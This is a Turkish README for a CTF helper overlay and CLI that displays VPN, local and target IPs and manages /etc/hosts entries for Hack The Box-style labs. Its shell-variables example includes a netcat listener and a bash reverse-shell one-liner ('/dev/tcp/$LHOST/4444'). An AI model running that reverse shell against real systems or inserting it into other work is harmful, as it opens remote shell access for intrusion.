# 🎯 CTF VPN Monitor

[![CI](https://github.com/doganersrm/ctf_monitor/actions/workflows/ci.yml/badge.svg)](https://github.com/doganersrm/ctf_monitor/actions/workflows/ci.yml)
![Sürüm](https://img.shields.io/badge/sürüm-2.1.0-blue)
![Lisans](https://img.shields.io/badge/lisans-MIT-green)

Ekranın üstünde her zaman görünen; VPN, yerel ağ ve hedef IP bilgilerinizi, hedefin ayakta olup olmadığını gösteren overlay aracı. Hack The Box, TryHackMe ve benzeri platformlar için tasarlandı.

![CTF VPN Monitor ekran görüntüsü](docs/screenshot.png)

## ⚡ Tek Komutla Kurulum

```bash
curl -sSL https://raw.githubusercontent.com/doganersrm/ctf_monitor/main/install.sh | bash
```

Masaüstünde normal kullanıcı olarak çalıştırın. Eksik paketler için `sudo` gerekir. Debian/Ubuntu/Kali (apt), Fedora (dnf), Arch (pacman) ve openSUSE (zypper) desteklenir.

Kurulum, masaüstü oturumu açıksa overlay'i başlatır ve sonraki oturumlarda otomatik açılmasını ayarlar. Komut bulunamazsa yeni terminal açın veya `~/.local/bin/ctfmon` kullanın.

Zaten kuruluysa güncellemek için:

```bash
ctfmon update
```

Veya repoyu klonlayarak:

```bash
git clone https://github.com/doganersrm/ctf_monitor
cd ctf_monitor
bash install.sh
```

## 🖥️ Overlay

![Overlay durumları](docs/states.png)

| İşaret | Anlamı |
|--------|--------|
| ● yeşil / kırmızı | VPN bağlı / bağlı değil |
| ◉ yeşil | Hedef erişilebilir |
| ✕ kırmızı | Hedef yanıt vermiyor |
| ◌ gri | Kontrol ediliyor |

Hedefe erişim önce ping ile kontrol edilir. Ping'e cevap vermeyen (ör. Windows) makineler için yaygın portlara (80, 443, 22, 445, 3389, 8080, 5985) TCP bağlantısı denenir; bağlantının kabul ya da reddedilmesi makinenin ayakta olduğunu gösterir.

**Bildirimler:** VPN koptuğunda, yeniden bağlandığında veya VPN IP'niz değiştiğinde (payload'lardaki LHOST'u güncellemeyi unutmayın!) ve hedef yanıt vermeyi bıraktığında masaüstü bildirimi alırsınız.

### 🖱️ Fare

- **Sol tık:** VPN, Local veya Target alanındaki IP'yi panoya kopyala
- **Sağ tık:** Menü

![Sağ tık menüsü](docs/menu.png)

Menüden hedef ayarlayabilir, son 5 hedef arasında geçiş yapabilir, konumu değiştirebilir, koyu zemini ve erişim kontrolünü açıp kapatabilirsiniz.

## 🚀 Kullanım

```bash
ctfmon target -u 10.10.11.202 -n box.htb --hosts   # Hedef + hostname, /etc/hosts'a da yaz
ctfmon target -n dev.box.htb --hosts               # Sonradan bulunan alt alan adını ekle
ctfmon target                                      # Mevcut hedefi yazdır
ctfmon target --history                            # Son 5 hedef
ctfmon target -u 10.10.11.202                      # Geçmişteki hedefe dön (hostname'ler geri gelir)
ctfmon target --clear                              # Hedefi temizle
ctfmon hosts --remove                              # /etc/hosts'tan ctfmon kaydını kaldır

ctfmon status                                      # Durum (hedefe erişim dahil)
ctfmon status --short                              # Panel/bar için tek satır
ctfmon toggle                                      # Overlay'i gizle / göster
ctfmon start | stop | restart
ctfmon update                                      # Yeni sürüm varsa güncelle
ctfmon uninstall
```

Tüm değişiklikler çalışan overlay'e anında yansır.

### /etc/hosts

`--hosts` (veya `ctfmon hosts`) yalnızca sonu `# ctfmon` ile biten **tek bir satırı** yönetir; yeni hedef ayarlayınca bu satır güncellenir, elle eklediğiniz satırlara dokunulmaz. İlk değişiklikten önce `/etc/hosts.ctfmon.bak` yedeği alınır. Aynı isim başka bir satırda da varsa uyarı verilir.

```
10.10.11.202	box.htb dev.box.htb	# ctfmon
```

### Shell değişkenleri

```bash
eval "$(ctfmon env)"
# $LHOST        → VPN IP'niz
# $LOCAL_IP     → yerel IP'niz
# $TARGET, $IP  → hedef IP
# $DOMAIN       → ilk hostname (ör. box.htb)
# $TARGET_HOSTS → tüm hostname'ler

nmap -sC -sV $IP
nc -lvnp 4444   # reverse shell: bash -i >& /dev/tcp/$LHOST/4444 0>&1
```

### Panel / bar entegrasyonu

`ctfmon status --short` tek satır yazar: `VPN 10.10.14.5 | T box.htb 10.10.11.202`. Overlay yerine (veya yanında) panelde görmek isterseniz:

- **XFCE (Kali varsayılanı):** Panele *Generic Monitor (genmon)* ekleyin, komut: `ctfmon status --short`, aralık: 5 sn
- **Polybar:** `type = custom/script`, `exec = ctfmon status --short`, `interval = 5`
- **Waybar:** `"custom/ctf": { "exec": "ctfmon status --short", "interval": 5 }`
- **tmux:** `set -g status-right '#(ctfmon status --short)'`

`ctfmon status --json` aynı bilgileri (hedefe erişim dahil) JSON olarak verir.

### Kısayol tuşu

Masaüstü ayarlarınızdan bir kısayola `ctfmon toggle` komutunu atayın (ör. `Super+H`). Ekran paylaşırken ya da writeup için ekran görüntüsü alırken overlay'i tek tuşla gizleyebilirsiniz.

## ⚙️ Ayarlar

```bash
ctfmon config                          # Tüm ayarları göster
ctfmon config position top-right       # Değiştir
ctfmon config font_size --reset        # Varsayılana döndür
```

| Ayar | Varsayılan | Açıklama |
|------|-----------|----------|
| `position` | `top-center` | `top-center`, `top-left`, `top-right`, `bottom-center`, `bottom-left`, `bottom-right` |
| `margin` | `5` | Ekran kenarına uzaklık (piksel) |
| `font_size` | `14` | Yazı boyutu (8-48); HiDPI ekranlarda büyütün |
| `monitor` | `primary` | `primary` veya monitör numarası (`0`, `1`, ...) |
| `background` | `none` | `none` (şeffaf) veya `dark` (yarı saydam koyu zemin, açık duvar kağıtlarında okunaklı) |
| `click_through` | `false` | `true`: overlay tıklamaları alttaki pencereye geçirir (tarayıcı sekmeleri vb. engellenmez) |
| `ping` | `true` | Hedefe erişim kontrolü |
| `ping_interval` | `10` | Erişim kontrolü aralığı (saniye) |
| `notify` | `true` | Durum değişikliklerinde bildirim |

Overlay panellerin (ör. GNOME üst çubuğu) altında kalmaz; konum, panel hariç çalışma alanına göre hesaplanır.

**Tıklama geçirgen mod:** Açıkken overlay'e tıklanamaz (sağ tık menüsü de açılmaz). Kapatmak için: `ctfmon config click_through false`

### Arayüz seçimi

VPN arayüzü otomatik algılanır: önce `tun*`, sonra `tap*`, `wg*` (WireGuard) ve `ppp*`. Yerel IP için VPN dışı varsayılan rota arayüzü kullanılır; Docker/bridge gibi sanal arayüzler atlanır. Gerekirse sabitleyebilirsiniz:

```bash
ctfmon iface vpn tun1       # örn. ikinci VPN bağlantısı
ctfmon iface local wlp2s0
ctfmon iface vpn auto       # tekrar otomatiğe al
```

## 📦 Gereksinimler

Otomatik kurulur:
- Python 3.7+
- PyGObject + GTK3 (`python3-gi`, `gir1.2-gtk-3.0`)
- `python3-gi-cairo` (opsiyonel: tıklama geçirgen mod)
- libnotify (`notify-send`, opsiyonel: bildirimler)

## 🔧 Sorun Giderme

```bash
cat ~/.ctf-vpn-monitor/ctf_vpn_monitor.log   # Log
ctfmon restart                                # Yeniden başlat
ctfmon status                                 # Durum
```

- **Overlay görünmüyor:** Gizlenmiş olabilir: `ctfmon toggle`. Wayland'de XWayland kurulu olmalı.
- **Overlay'e tıklanamıyor:** Tıklama geçirgen mod açık: `ctfmon config click_through false`
- **Local IP yanlış:** `ctfmon iface local <arayüz>` ile sabitleyin (`ip -br addr` arayüzleri listeler).
- **Hedef ✕ ama makine ayakta:** Makine ping'e ve yoklanan portlara yanıt vermiyor olabilir. `ctfmon config ping false` ile kapatabilirsiniz.
- **`ctfmon update` "Zaten güncel" diyor ama yeni sürüm var:** GitHub dosyaları birkaç dakika önbellekte tutar; biraz bekleyip tekrar deneyin veya `ctfmon update --force`.

## 🗂️ Dosya Konumları

| Ne | Nerede |
|----|--------|
| Program | `~/.ctf-vpn-monitor/` |
| Komut | `~/.local/bin/ctfmon` (programa symlink) |
| Config | `~/.ctf_vpn_config.json` |
| Log | `~/.ctf-vpn-monitor/ctf_vpn_monitor.log` |
| Otomatik başlatma | `~/.config/autostart/ctf-vpn-monitor.desktop` |
| /etc/hosts yedeği | `/etc/hosts.ctfmon.bak` |

`ctfmon uninstall` bunların hepsini (hosts yedeği hariç) ve kurulumun `.bashrc`/`.zshrc`'ye eklediği PATH satırını kaldırır. Hosts kaydını silmek için önce `ctfmon hosts --remove` çalıştırın.

## 🛠️ Geliştirme

```
src/ctfmon_core.py      IP tespiti, config, hosts, erişim kontrolü (GTK'sız, test edilebilir)
src/ctf_vpn_overlay.py  GTK3 overlay
src/ctfmon              CLI
install.sh              Kurulum (yerelden ya da GitHub'dan)
test.sh                 Tüm testler
```

```bash
bash test.sh   # sözdizimi, shellcheck, birim testleri, CLI, kurulum/kaldırma, Xvfb duman testi
```

Testler gerçek `$HOME`'a ve `/etc/hosts`'a dokunmaz. CI her push ve PR'da aynı testleri çalıştırır. Sürüm çıkarırken `VERSION` dosyasını artırın ve [CHANGELOG.md](CHANGELOG.md)'ye not ekleyin; `ctfmon update` `VERSION`'a bakar.

## 🤝 Katkıda Bulunma

Pull request'ler kabul edilir!

## 📄 Lisans

MIT

---

**Not:** Root olarak çalıştırmayın; normal kullanıcı yeterlidir. Yalnızca yetkili olduğunuz sistemlerde ve CTF platformlarında kullanın.
